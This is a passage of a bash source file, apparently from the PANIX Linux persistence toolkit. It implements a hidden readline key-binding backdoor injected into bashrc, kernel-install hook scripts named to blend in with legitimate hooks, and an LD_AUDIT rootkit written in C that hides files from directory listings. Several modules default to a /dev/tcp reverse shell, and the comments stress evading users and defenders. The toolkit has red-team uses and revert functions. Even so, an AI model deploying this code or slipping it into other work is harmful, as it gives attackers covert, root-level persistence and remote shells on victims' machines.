	local payload=""
	local trigger_key='\C-]'
	local trigger_desc="Ctrl+]"

	# Readline INPUTRC key binding persistence.
	#
	# Injects a bash `bind -x` directive into the system or user bashrc
	# that binds a rarely-used key sequence to silently execute a payload.
	#
	# When the trigger key is pressed in any interactive bash session:
	#   - The payload fires in the background
	#   - No visible output appears
	#   - The current command line is preserved
	#   - The user notices nothing
	#
	# Default trigger: Ctrl+] (\C-]) — the "character-search-forward"
	# function that is virtually never used interactively.
	#
	# Root: injects into /etc/bash.bashrc (or /etc/bashrc on RHEL).
	# Non-root: injects into ~/.bashrc.
	#
	# Cross-distro: any system with bash.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_inputrc() {
		echo "Usage: ./panix.sh --inputrc [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --trigger <key>                    Readline key sequence (default: \\C-] i.e. Ctrl+])"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --trigger <key>                    Readline key sequence (default: \\C-] i.e. Ctrl+])"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--trigger )
				shift
				trigger_key="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (uses Ctrl+] as trigger):"
				echo "sudo ./panix.sh --inputrc --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --inputrc --custom --payload 'nohup /tmp/backdoor.sh > /dev/null 2>&1 &'"
				echo ""
				echo "Note: Only \\C-] (Ctrl+]) is recommended. Keys like Ctrl+R, Ctrl+X,"
				echo "and Ctrl+T have special readline roles and may not work reliably."
				exit 0
				;;
			--help|-h )
				usage_inputrc
				exit 0
				;;
			* )
				echo "Invalid option for --inputrc: $1"
				echo "Try './panix.sh --inputrc --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --inputrc --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --inputrc --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --inputrc --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --inputrc --help' for more information."
		exit 1
	fi

	# ================================================================
	# Resolve trigger key description for summary
	# ================================================================

	case "$trigger_key" in
		'\C-]'|'\\C-]') trigger_desc="Ctrl+]" ;;
		'\C-t'|'\\C-t') trigger_desc="Ctrl+T" ;;
		'\C-x\C-r'|'\\C-x\\C-r') trigger_desc="Ctrl+X Ctrl+R" ;;
		'\C-x\C-p'|'\\C-x\\C-p') trigger_desc="Ctrl+X Ctrl+P" ;;
		*) trigger_desc="$trigger_key" ;;
	esac

	# ================================================================
	# Step 1: Determine target file
	# ================================================================

	local is_root=0
	local target_file=""

	if check_root; then
		is_root=1
		# Debian/Ubuntu: /etc/bash.bashrc
		# RHEL/CentOS/Fedora: /etc/bashrc
		if [[ -f /etc/bash.bashrc ]]; then
			target_file="/etc/bash.bashrc"
		elif [[ -f /etc/bashrc ]]; then
			target_file="/etc/bashrc"
		else
			# Create it — Debian convention
			target_file="/etc/bash.bashrc"
		fi
	else
		target_file="${HOME}/.bashrc"
	fi

	echo "[*] Target file: $target_file"
	echo "[*] Trigger key: $trigger_desc ($trigger_key)"

	# ================================================================
	# Step 2: Check for existing injection
	# ================================================================

	if grep -q "PANIX_INPUTRC" "$target_file" 2>/dev/null; then
		echo "[!] Warning: PANIX inputrc injection already present in $target_file"
		echo "[!] Revert first with: ./panix.sh --revert inputrc"
		exit 1
	fi

	# ================================================================
	# Step 3: Back up and inject
	# ================================================================

	if [[ -f "$target_file" ]]; then
		cp "$target_file" "${target_file}.panix.bak"
		echo "[*] Backed up $target_file"
	fi

	# The injected block:
	#   - Defines a function with an innocuous name (__rl_hist_sync)
	#   - Rate-limits execution to once per 30 seconds
	#   - Binds the trigger key via bash's bind -x
	#   - bind -x executes the function SILENTLY — no output, current
	#     command line is preserved, user sees nothing
	#   - The 2>/dev/null on bind suppresses errors if sourced by non-bash
	cat >> "$target_file" << INPUTRC_EOF

# Readline history synchronization helper # PANIX_INPUTRC_START
__rl_hist_sync() {
    local _f="/tmp/.rl_hs.lock"
    local _c=30
    if [ -f "\$_f" ]; then
        local _l=\$(stat -c %Y "\$_f" 2>/dev/null || echo 0)
        local _n=\$(date +%s)
        if [ \$((_n - _l)) -lt \$_c ]; then
            return 0
        fi
    fi
    touch "\$_f" 2>/dev/null
    ${payload} # PANIX
}
bind -x '"${trigger_key}": __rl_hist_sync' 2>/dev/null
# PANIX_INPUTRC_END
INPUTRC_EOF

	echo "[+] Injected readline key binding into $target_file"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Readline INPUTRC key binding persistence established!"
	echo "[*] Target file:    $target_file"
	echo "[*] Trigger key:    $trigger_desc ($trigger_key)"
	echo "[*] Function name:  __rl_hist_sync"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: press $trigger_desc in any interactive bash session."
	echo "[*] ONLY $trigger_desc is hooked — no other keys are affected."
	echo "[*] Execution is SILENT — no visible output, command line preserved."
	echo "[*] Rate-limited to once per 30 seconds."
	echo ""
	echo "[*] Activates in: any new interactive bash shell (SSH, terminal, 'bash')."
	echo "[*] Mechanism: bash 'bind -x' — executes shell command on key press"
	echo "[*]   without displaying anything or altering the current input line."
	echo "[*] To test: open a new bash shell, then press $trigger_desc."
	echo ""
	echo "[*] Note: Ctrl+C and Ctrl+Z cannot be intercepted — they are terminal"
	echo "[*]   signals (SIGINT/SIGTSTP) handled by the kernel's tty driver"
	echo "[*]   before readline sees the keystroke."
	echo "[*]   Ctrl+R (reverse-search) and Ctrl+X (prefix key) also cannot be"
	echo "[*]   reliably overridden due to special readline handling."
}

# Revert Module: revert_inputrc.sh
revert_inputrc() {
	usage_revert_inputrc() {
		echo "Usage: ./panix.sh --revert inputrc"
		echo "Reverts any changes made by the setup_inputrc module."
	}

	local found=0

	# ================================================================
	# Step 1: Remove from system-wide bashrc files (root)
	# ================================================================

	if check_root; then
		for target_file in /etc/bash.bashrc /etc/bashrc; do
			if [[ -f "$target_file" ]] && grep -q "PANIX_INPUTRC" "$target_file" 2>/dev/null; then
				sed -i '/# PANIX_INPUTRC_START/,/# PANIX_INPUTRC_END/d' "$target_file"
				echo "[+] Removed readline injection from $target_file"
				found=1
			fi

			if [[ -f "${target_file}.panix.bak" ]]; then
				rm -f "${target_file}.panix.bak"
				echo "[+] Removed backup: ${target_file}.panix.bak"
				found=1
			fi
		done
	fi

	# ================================================================
	# Step 2: Remove from user bashrc files
	# ================================================================

	local user_homes=()
	if check_root; then
		for user_home in /home/*; do
			[[ -d "$user_home" ]] && user_homes+=("$user_home")
		done
		user_homes+=("/root")
	else
		user_homes+=("$HOME")
	fi

	for user_home in "${user_homes[@]}"; do
		local user_bashrc="${user_home}/.bashrc"
		if [[ -f "$user_bashrc" ]] && grep -q "PANIX_INPUTRC" "$user_bashrc" 2>/dev/null; then
			sed -i '/# PANIX_INPUTRC_START/,/# PANIX_INPUTRC_END/d' "$user_bashrc"
			echo "[+] Removed readline injection from $user_bashrc"
			found=1
		fi

		if [[ -f "${user_bashrc}.panix.bak" ]]; then
			rm -f "${user_bashrc}.panix.bak"
			echo "[+] Removed backup: ${user_bashrc}.panix.bak"
			found=1
		fi
	done

	# ================================================================
	# Step 3: Clean up lockfile
	# ================================================================

	if [[ -f /tmp/.rl_hs.lock ]]; then
		rm -f /tmp/.rl_hs.lock
		echo "[+] Removed rate-limit lockfile."
		found=1
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX readline/inputrc persistence artifacts found."
	else
		echo "[+] Readline INPUTRC key binding persistence reverted."
	fi

	return 0
}

# Module: setup_kernel_hook.sh
setup_kernel_hook() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Kernel install hook persistence.
	#
	# Abuses kernel package installation hooks to execute a payload
	# whenever a new kernel is installed or updated via the system
	# package manager.
	#
	# Debian/Ubuntu: /etc/kernel/postinst.d/
	#   Scripts here are executed by kernel package postinst maintainer
	#   scripts after installing a new kernel image. They receive the
	#   kernel version and image path as arguments.
	#
	# RHEL/Fedora/CentOS: /etc/kernel/install.d/
	#   kernel-install(8) runs scripts in this directory during kernel
	#   installation (called by RPM scriptlets). Scripts receive the
	#   subcommand (add/remove), kernel version, and boot directory.
	#
	# This is a "sleeper" persistence technique:
	#   - Only fires during kernel updates (apt upgrade / dnf update)
	#   - Fires with root privileges (package manager runs as root)
	#   - Very rarely audited — defenders check cron, systemd, profiles
	#   - Scripts persist indefinitely in these directories
	#   - Blends in with legitimate kernel hooks (DKMS, initramfs, etc.)
	#
	# Root only: kernel hook directories are owned by root.
	#
	# Cross-distro: Debian-family uses postinst.d/, RHEL-family uses
	# install.d/. The module auto-detects the correct directory.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_kernel_hook() {
		echo "Usage: ./panix.sh --kernel-hook [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --kernel-hook --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --kernel-hook --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_kernel_hook
				exit 0
				;;
			* )
				echo "Invalid option for --kernel-hook: $1"
				echo "Try './panix.sh --kernel-hook --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "Kernel hook directories are owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --kernel-hook --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --kernel-hook --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --kernel-hook --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --kernel-hook --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the kernel hook directory
	# ================================================================
	# Debian/Ubuntu: /etc/kernel/postinst.d/ (+ postrm.d/)
	# RHEL/Fedora:   /etc/kernel/install.d/
	# Both may exist on some systems — deploy to whichever is present.

	local hook_dirs=()
	local hook_type=""

	if [[ -d /etc/kernel/postinst.d ]]; then
		hook_dirs+=("/etc/kernel/postinst.d")
		hook_type="postinst"
		echo "[*] Detected Debian-style kernel hooks: /etc/kernel/postinst.d/"
	fi

	if [[ -d /etc/kernel/install.d ]]; then
		hook_dirs+=("/etc/kernel/install.d")
		hook_type="kernel-install"
		echo "[*] Detected RHEL-style kernel hooks: /etc/kernel/install.d/"
	fi

	# If neither exists, try to create the appropriate one
	if [[ ${#hook_dirs[@]} -eq 0 ]]; then
		# Detect distro family
		local distro_family=""
		if [[ -f /etc/os-release ]]; then
			. /etc/os-release
			distro_family="${ID_LIKE:-$ID}"
		fi

		case "$distro_family" in
			*debian*|*ubuntu*|*mint*|*kali*)
				mkdir -p /etc/kernel/postinst.d
				hook_dirs+=("/etc/kernel/postinst.d")
				hook_type="postinst"
				echo "[*] Created /etc/kernel/postinst.d/ (Debian-style)"
				;;
			*rhel*|*centos*|*fedora*|*suse*|*opensuse*)
				mkdir -p /etc/kernel/install.d
				hook_dirs+=("/etc/kernel/install.d")
				hook_type="kernel-install"
				echo "[*] Created /etc/kernel/install.d/ (RHEL-style)"
				;;
			*)
				# Try both common paths
				if command -v dpkg &>/dev/null; then
					mkdir -p /etc/kernel/postinst.d
					hook_dirs+=("/etc/kernel/postinst.d")
					hook_type="postinst"
					echo "[*] Created /etc/kernel/postinst.d/ (detected dpkg)"
				elif command -v rpm &>/dev/null; then
					mkdir -p /etc/kernel/install.d
					hook_dirs+=("/etc/kernel/install.d")
					hook_type="kernel-install"
					echo "[*] Created /etc/kernel/install.d/ (detected rpm)"
				else
					echo "[-] Error: Could not detect kernel hook directory."
					echo "    Neither /etc/kernel/postinst.d/ nor /etc/kernel/install.d/ exists."
					echo "    Create one manually and retry."
					exit 1
				fi
				;;
		esac
	fi

	# ================================================================
	# Step 2: Create the hook scripts
	# ================================================================
	# The hook script must:
	#   - Have a plausible name that blends with existing hooks
	#   - Be executable
	#   - Exit 0 (non-zero exit may abort kernel installation)
	#   - Run the payload in the background (don't block the install)

	local deployed=0

	for hook_dir in "${hook_dirs[@]}"; do
		local hook_script=""

		if [[ "$hook_dir" == *"postinst.d"* ]]; then
			# Debian-style: scripts receive kernel version + image path
			# Name it to blend with existing hooks like initramfs, DKMS
			hook_script="${hook_dir}/zz-update-signatures"

			cat > "$hook_script" << 'HOOK_HEADER'
#!/bin/sh
# Update module signature database after kernel install
# This hook runs after a new kernel image is installed.
# Arguments: $1 = kernel version, $2 = kernel image path

set -e
HOOK_HEADER

			# Append the payload (runs in background, exits clean)
			cat >> "$hook_script" << HOOK_PAYLOAD
${payload} # PANIX

exit 0
HOOK_PAYLOAD

			echo "[+] Created Debian postinst hook: $hook_script"

		elif [[ "$hook_dir" == *"install.d"* ]]; then
			# RHEL-style: kernel-install scripts receive subcommand, version, bootdir
			# Names are numbered (e.g., 50-depmod.install, 90-loaderentry.install)
			hook_script="${hook_dir}/99-signatures.install"

			cat > "$hook_script" << 'HOOK_HEADER'
#!/bin/bash
# Update module signature database
# kernel-install hook — runs on kernel add/remove
# Arguments: $1 = add|remove, $2 = kernel version, $3 = boot dir

# Only run on 'add' (new kernel installation)
if [ "$1" != "add" ]; then
    exit 0
fi
HOOK_HEADER

			cat >> "$hook_script" << HOOK_PAYLOAD
${payload} # PANIX

exit 0
HOOK_PAYLOAD

			echo "[+] Created RHEL kernel-install hook: $hook_script"
		fi

		if [[ -n "$hook_script" ]]; then
			chmod 0755 "$hook_script"
			deployed=$((deployed + 1))
		fi
	done

	if [[ $deployed -eq 0 ]]; then
		echo "[-] Error: Failed to create any kernel hook scripts."
		exit 1
	fi

	# ================================================================
	# Step 3: Show existing hooks for context
	# ================================================================

	echo ""
	echo "[*] Existing kernel hooks on this system (for context):"
	for hook_dir in "${hook_dirs[@]}"; do
		echo "    $hook_dir/:"
		if ls "$hook_dir"/* &>/dev/null 2>&1; then
			for hook in "$hook_dir"/*; do
				[[ -f "$hook" ]] && echo "      $(basename "$hook")"
			done
		else
			echo "      (empty)"
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Kernel install hook persistence established!"
	for hook_dir in "${hook_dirs[@]}"; do
		if [[ "$hook_dir" == *"postinst.d"* ]]; then
			echo "[*] Hook: ${hook_dir}/zz-update-signatures"
		elif [[ "$hook_dir" == *"install.d"* ]]; then
			echo "[*] Hook: ${hook_dir}/99-signatures.install"
		fi
	done
	echo ""
	echo "[*] This is a 'sleeper' persistence technique:"
	echo "    - Fires only during kernel package installation (apt upgrade / dnf update)"
	echo "    - Runs with root privileges (package manager context)"
	echo "    - Blends in with legitimate kernel hooks (DKMS, initramfs, etc.)"
	echo ""
	echo "[*] Trigger conditions:"
	echo "    - apt install linux-image-*  (Debian/Ubuntu)"
	echo "    - dnf update kernel          (RHEL/Fedora)"
	echo "    - yum update kernel          (CentOS)"
	echo "    - Any system update that includes a new kernel"
	echo ""
	echo "[*] Caveats:"
	echo "    - Only fires during kernel updates (not on every boot)"
	echo "    - If no kernel updates occur, the payload never triggers"
	echo "    - Ideal as a supplementary persistence mechanism alongside"
	echo "      always-on techniques"
	echo ""
	echo "[*] To test manually (Debian/Ubuntu):"
	echo "    sudo /etc/kernel/postinst.d/zz-update-signatures \$(uname -r) /boot/vmlinuz-\$(uname -r)"
	if [[ -d /etc/kernel/install.d ]]; then
		echo "[*] To test manually (RHEL/Fedora):"
		echo "    sudo /etc/kernel/install.d/99-signatures.install add \$(uname -r) /boot"
	fi
}

# Revert Module: revert_kernel_hook.sh
revert_kernel_hook() {
	usage_revert_kernel_hook() {
		echo "Usage: ./panix.sh --revert kernel-hook"
		echo "Reverts any changes made by the setup_kernel_hook module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Remove Debian-style postinst.d hooks
	# ================================================================

	local postinst_hook="/etc/kernel/postinst.d/zz-update-signatures"
	if [[ -f "$postinst_hook" ]]; then
		if grep -q "# PANIX" "$postinst_hook" 2>/dev/null; then
			rm -f "$postinst_hook"
			echo "[+] Removed Debian postinst hook: $postinst_hook"
			found=1
		fi
	fi

	# Also scan for any other PANIX-marked scripts in postinst.d
	if [[ -d /etc/kernel/postinst.d ]]; then
		for hook in /etc/kernel/postinst.d/*; do
			[[ -f "$hook" ]] || continue
			if grep -q "# PANIX" "$hook" 2>/dev/null; then
				rm -f "$hook"
				echo "[+] Removed PANIX kernel hook: $hook"
				found=1
			fi
		done
	fi

	# Also check postrm.d (in case a future version adds removal hooks)
	if [[ -d /etc/kernel/postrm.d ]]; then
		for hook in /etc/kernel/postrm.d/*; do
			[[ -f "$hook" ]] || continue
			if grep -q "# PANIX" "$hook" 2>/dev/null; then
				rm -f "$hook"
				echo "[+] Removed PANIX kernel hook: $hook"
				found=1
			fi
		done
	fi

	# ================================================================
	# Step 2: Remove RHEL-style install.d hooks
	# ================================================================

	local install_hook="/etc/kernel/install.d/99-signatures.install"
	if [[ -f "$install_hook" ]]; then
		if grep -q "# PANIX" "$install_hook" 2>/dev/null; then
			rm -f "$install_hook"
			echo "[+] Removed RHEL kernel-install hook: $install_hook"
			found=1
		fi
	fi

	# Also scan for any other PANIX-marked scripts in install.d
	if [[ -d /etc/kernel/install.d ]]; then
		for hook in /etc/kernel/install.d/*; do
			[[ -f "$hook" ]] || continue
			if grep -q "# PANIX" "$hook" 2>/dev/null; then
				rm -f "$hook"
				echo "[+] Removed PANIX kernel hook: $hook"
				found=1
			fi
		done
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX kernel hook persistence artifacts found."
	else
		echo "[+] Kernel install hook persistence reverted."
	fi

	return 0
}

# Module: setup_ld_audit.sh
setup_ld_audit() {
	local default=0
	local magic="panix_"

	# LD_AUDIT file-hiding rootkit (educational / technique showcase).
	#
	# This module demonstrates the LD_AUDIT technique (rtld-audit(7))
	# for hiding files from directory listings. It is NOT strict
	# persistence — it is a persistence ENABLER that conceals artifacts
	# whose names start with a configurable magic prefix.
	#
	# How it works:
	#   1. Compile a shared library implementing the rtld-audit API
	#      (la_version, la_objopen, la_symbind64).
	#   2. la_symbind64 intercepts readdir/readdir64 symbol bindings
	#      and redirects them to wrapper functions.
	#   3. Wrappers skip directory entries starting with the magic prefix.
	#   4. Register the library via LD_AUDIT in /etc/environment (root)
	#      or shell profiles (non-root).
	#
	# Result: ls, find, tree, file managers etc. silently skip magic-
	# prefixed entries. Direct access by name still works.
	#
	# Limitations (important — this is an educational module):
	#   - LD_AUDIT is stripped from SUID binary environments by the
	#     kernel, so sudo/su/passwd invocations are NOT affected.
	#   - The LD_AUDIT variable is visible in /proc/PID/environ.
	#   - /etc/environment is a regular readable file.
	#   - Only affects processes spawned with the env var — daemons
	#     started by systemd service units are NOT affected.
	#   - x86-64 only (la_symbind64). 32-bit needs la_symbind32.
	#
	# MITRE ATT&CK: T1574.006 (Hijack Execution Flow: Dynamic Linker)
	#              + T1564.001 (Hide Artifacts: Hidden Files and Directories)
	#
	# Ref: man rtld-audit, man ld.so

	usage_ld_audit() {
		echo "Usage: ./panix.sh --ld-audit [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Deploy LD_AUDIT file-hiding rootkit"
		echo "  --magic <prefix>                   Magic prefix to hide (default: panix_)"
		echo "--help|-h                          Show this help message"
		echo ""
		echo "NOTE: This is an educational module showcasing the LD_AUDIT technique."
		echo "      It is NOT strict persistence — it enables persistence by hiding"
		echo "      files from directory listings (ls, find, etc.)."
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--magic )
				shift
				magic="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --ld-audit --default"
				echo ""
				echo "--default (custom prefix):"
				echo "sudo ./panix.sh --ld-audit --default --magic .hidden_"
				echo ""
				echo "Non-root:"
				echo "./panix.sh --ld-audit --default"
				exit 0
				;;
			--help|-h )
				usage_ld_audit
				exit 0
				;;
			* )
				echo "Invalid option for --ld-audit: $1"
				echo "Try './panix.sh --ld-audit --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 0 ]]; then
		echo "Error: --default must be specified."
		echo "Try './panix.sh --ld-audit --help' for more information."
		exit 1
	fi

	if [[ -z "$magic" ]]; then
		echo "Error: --magic prefix cannot be empty."
		exit 1
	fi

	# ================================================================
	# Step 1: Check for a C compiler
	# ================================================================

	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "[-] Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# ================================================================
	# Step 2: Determine installation paths
	# ================================================================

	local so_name="panix_ld_audit.so"
	local so_dir=""
	local env_target=""

	if check_root; then
		# Root: install system-wide
		for candidate in /usr/local/lib /usr/lib /lib; do
			if [[ -d "$candidate" ]]; then
				so_dir="$candidate"
				break
			fi
		done
		if [[ -z "$so_dir" ]]; then
			so_dir="/usr/local/lib"
			mkdir -p "$so_dir"
		fi
		env_target="/etc/environment"
	else
		# Non-root: install in user directory
		so_dir="$HOME/.local/lib"
		mkdir -p "$so_dir"
		env_target=""  # Will use shell profiles
	fi

	local so_path="${so_dir}/${so_name}"
	echo "[*] Shared library path: $so_path"
	echo "[*] Magic prefix: $magic"

	# ================================================================
	# Step 3: Compile the LD_AUDIT shared library
	# ================================================================
	# The library implements the rtld-audit API:
	#   - la_version: required, returns the audit API version
	#   - la_objopen: returns flags to enable symbol binding auditing
	#   - la_symbind64: intercepts readdir/readdir64 and redirects
	#     to wrappers that filter entries with the magic prefix

	local c_source
	c_source=$(mktemp /tmp/.panix_ld_audit_XXXXXX.c)

	cat > "$c_source" << 'CEOF'
// PANIX LD_AUDIT file-hiding rootkit (educational)
// Hides directory entries starting with a magic prefix from readdir/readdir64.
// Uses the rtld-audit API (la_version, la_objopen, la_symbind64).

#define _GNU_SOURCE
#include <link.h>
#include <string.h>
#include <dirent.h>
#include <elf.h>
#include <stdint.h>

#define MAGIC_PREFIX "PANIX_MAGIC_PREFIX"
#define MAGIC_LEN (sizeof(MAGIC_PREFIX) - 1)

// ---- Original function pointers ----
static struct dirent  *(*real_readdir)(DIR *)   = (void *)0;
static struct dirent64 *(*real_readdir64)(DIR *) = (void *)0;

// ---- Wrapper: readdir ----
static struct dirent *wrap_readdir(DIR *dirp) {
    struct dirent *entry;
    while ((entry = real_readdir(dirp)) != (void *)0) {
        if (strncmp(entry->d_name, MAGIC_PREFIX, MAGIC_LEN) != 0)
            return entry;
    }
    return (void *)0;
}

// ---- Wrapper: readdir64 ----
static struct dirent64 *wrap_readdir64(DIR *dirp) {
    struct dirent64 *entry;
    while ((entry = real_readdir64(dirp)) != (void *)0) {
        if (strncmp(entry->d_name, MAGIC_PREFIX, MAGIC_LEN) != 0)
            return entry;
    }
    return (void *)0;
}

// ---- la_version (required) ----
unsigned int la_version(unsigned int version) {
    return version;
}

// ---- la_objopen: enable symbol auditing for all objects ----
unsigned int la_objopen(struct link_map *map, Lmid_t lmid, uintptr_t *cookie) {
    return LA_FLG_BINDTO | LA_FLG_BINDFROM;
}

// ---- la_symbind64: intercept readdir/readdir64 bindings ----
uintptr_t la_symbind64(Elf64_Sym *sym, unsigned int ndx,
                        uintptr_t *refcook, uintptr_t *defcook,
                        unsigned int *flags, const char *symname) {
    if (strcmp(symname, "readdir") == 0) {
        real_readdir = (typeof(real_readdir))sym->st_value;
        return (uintptr_t)wrap_readdir;
    }
    if (strcmp(symname, "readdir64") == 0) {
        real_readdir64 = (typeof(real_readdir64))sym->st_value;
        return (uintptr_t)wrap_readdir64;
    }
    return sym->st_value;
}
CEOF

	# Replace the magic prefix placeholder
	sed -i "s|PANIX_MAGIC_PREFIX|${magic}|" "$c_source"

	echo "[*] Compiling LD_AUDIT shared library..."
	"$compiler" -shared -fPIC -o "$so_path" "$c_source" -ldl 2>/dev/null
	if [[ $? -ne 0 ]]; then
		# Retry without -ldl (some systems have it built into libc)
		"$compiler" -shared -fPIC -o "$so_path" "$c_source" 2>/dev/null
		if [[ $? -ne 0 ]]; then
			echo "[-] Error: Failed to compile LD_AUDIT shared library."
			rm -f "$c_source"
			exit 1
		fi
	fi

	chmod 0644 "$so_path"
	rm -f "$c_source"
	echo "[+] Compiled: $so_path"

	# ================================================================
	# Step 4: Register LD_AUDIT in the environment
	# ================================================================

	local registered=0

	if check_root; then
		# Root: /etc/environment (system-wide, PAM-sourced)
		if [[ -f "$env_target" ]]; then
			# Remove any existing LD_AUDIT line first
			sed -i '/^LD_AUDIT=/d' "$env_target"
		fi

		# Back up
		if [[ -f "$env_target" ]] && ! [[ -f "${env_target}.panix.bak" ]]; then
			cp "$env_target" "${env_target}.panix.bak"
			echo "[+] Backed up $env_target"
		fi

		echo "LD_AUDIT=${so_path}" >> "$env_target"
		echo "[+] Registered LD_AUDIT in $env_target"
		registered=1

		# Also add to /etc/profile.d/ for login shells
		local profiled="/etc/profile.d/panix_ld_audit.sh"
		printf '#!/bin/sh\n# PANIX LD_AUDIT\nexport LD_AUDIT="%s"\n' "$so_path" > "$profiled"
		chmod 0644 "$profiled"
		echo "[+] Created $profiled"

		# Also add to /etc/bash.bashrc for non-login interactive shells
		local marker="# PANIX_LD_AUDIT"
		local bashrc="/etc/bash.bashrc"
		if [[ -f "$bashrc" ]]; then
			sed -i "/${marker}/d" "$bashrc"
			echo "export LD_AUDIT=\"${so_path}\" ${marker}" >> "$bashrc"
			echo "[+] Registered LD_AUDIT in $bashrc"
		fi
	else
		# Non-root: shell profiles
		local profiles=()
		[[ -f "$HOME/.bashrc" ]] && profiles+=("$HOME/.bashrc")
		[[ -f "$HOME/.profile" ]] && profiles+=("$HOME/.profile")
		[[ -f "$HOME/.zshrc" ]] && profiles+=("$HOME/.zshrc")

		# If no existing profiles, fall back to .bashrc
		if [[ ${#profiles[@]} -eq 0 ]]; then
			profiles=("$HOME/.bashrc")
		fi

		local marker="# PANIX_LD_AUDIT"
		local export_line="export LD_AUDIT=\"${so_path}\" ${marker}"

		for profile in "${profiles[@]}"; do
			# Remove existing PANIX LD_AUDIT lines
			if [[ -f "$profile" ]]; then
				sed -i "/${marker}/d" "$profile"
			fi
			echo "$export_line" >> "$profile"
			echo "[+] Registered LD_AUDIT in $profile"
			registered=1
		done
	fi

	if [[ $registered -eq 0 ]]; then
		echo "[-] Error: Could not register LD_AUDIT in any environment file."
		rm -f "$so_path"
		exit 1
	fi

	# ================================================================
	# Step 5: Quick validation
	# ================================================================
	# Create a test file with the magic prefix and verify it's hidden

	local test_dir
	test_dir=$(mktemp -d /tmp/.panix_audit_test_XXXXXX)
	touch "${test_dir}/${magic}testfile"
	touch "${test_dir}/normal_file"

	# Run ls with LD_AUDIT set and check if magic file is hidden
	local ls_output
	ls_output=$(LD_AUDIT="$so_path" ls "$test_dir" 2>/dev/null)

	local validation_ok=1
	if echo "$ls_output" | grep -q "${magic}testfile"; then
		echo "[!] WARNING: Magic-prefixed file still visible in ls output."
		echo "[!] The LD_AUDIT hook may not be working correctly."
		validation_ok=0
	fi

	if ! echo "$ls_output" | grep -q "normal_file"; then
		echo "[!] WARNING: Normal file not visible — something is wrong."
